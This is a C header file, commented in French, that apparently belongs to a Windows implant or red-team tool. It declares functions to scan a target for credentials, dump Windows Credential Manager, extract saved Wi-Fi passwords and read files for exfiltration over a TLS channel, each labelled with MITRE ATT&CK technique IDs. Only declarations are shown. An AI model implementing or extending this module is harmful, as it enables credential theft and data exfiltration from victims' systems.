/*
 * loot.h — Localisation et exfiltration de fichiers sensibles
 *
 * MITRE ATT&CK :
 *   T1005     — Data from Local System
 *   T1555     — Credentials from Password Stores
 *   T1555.004 — Windows Credential Manager
 *   T1552     — Unsecured Credentials (Wi-Fi)
 */

#ifndef LOOT_H
#define LOOT_H

#define LOOT_BUFFER_SIZE 65536

/*
 * Scanne les emplacements connus de credentials et fichiers sensibles
 * sur la cible Windows. Retourne un rapport texte (malloc).
 * L'appelant doit free() le resultat.
 */
char *loot_scan(void);

/*
 * Lit un fichier en memoire pour exfiltration via le canal TLS.
 * Retourne les octets bruts (malloc), met la taille dans *out_size.
 * Max 16 Mo. En cas d'erreur, retourne NULL et *out_msg pointe
 * vers un message statique.
 */
unsigned char *loot_exfil(const char *path, long *out_size,
                          const char **out_msg);

/* Dump du Windows Credential Manager (T1555.004) */
char *loot_credentials(void);

/* Extraction des mots de passe Wi-Fi sauvegardés (T1552) */
char *loot_wifi(void);

#endif /* LOOT_H */
